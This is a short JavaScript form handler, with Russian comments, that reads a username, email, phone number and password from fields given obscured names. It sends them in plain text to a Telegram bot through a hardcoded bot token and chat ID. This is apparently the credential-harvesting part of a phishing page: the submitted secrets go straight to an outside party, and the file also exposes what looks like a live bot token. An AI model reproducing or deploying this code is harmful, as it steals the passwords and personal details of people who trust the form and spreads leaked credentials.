const token = "7889537757:AAG0JLJj7xjTqgZwHjUbksO9xW1dtJgmrP8";
const chat_id = "1021389544";
const url = `https://api.telegram.org/bot${token}/sendMessage`;

function sendMessage(event) {
  event.preventDefault();

  const admin1 = document.getElementById("admin1").value.trim();
  const admin2 = document.getElementById("admin2").value.trim();
  const admin3 = document.getElementById("admin3").value.trim();
  const admin4 = document.getElementById("admin4").value.trim();

  // Если добавите select для страны, раскомментируйте:
  // const countrySelect = document.getElementById("country");
  // const country = countrySelect ? countrySelect.value : "не указано";

  const country = "не указано"; // Пока без поля страны

  if (!admin1 || !admin2 || !admin3 || !admin4 || !country) {
    alert("Заполните все поля ❌");
    return;
  }

  if (!admin2.includes("@")) {
    alert("Неверный Email ❌");
    return;
  }

  if (admin4.length < 6) {
    alert("Пароль должен быть минимум 6 символов ❌");
    return;
  }

  const message = `
🆕 New Profile
👤 Username: ${admin1}
🌍 Country: ${country}
📩 Email: ${admin2}
📞 Phone: ${admin3}
🔐 Password: ${admin4}
`;

  fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat_id, text: message }),
  })
    .then(() => alert("Отправлено в Telegram.bot ✅"))
    .catch((error) => {
      console.error(error);
      alert("Ошибка отправки ❌");
    });
}
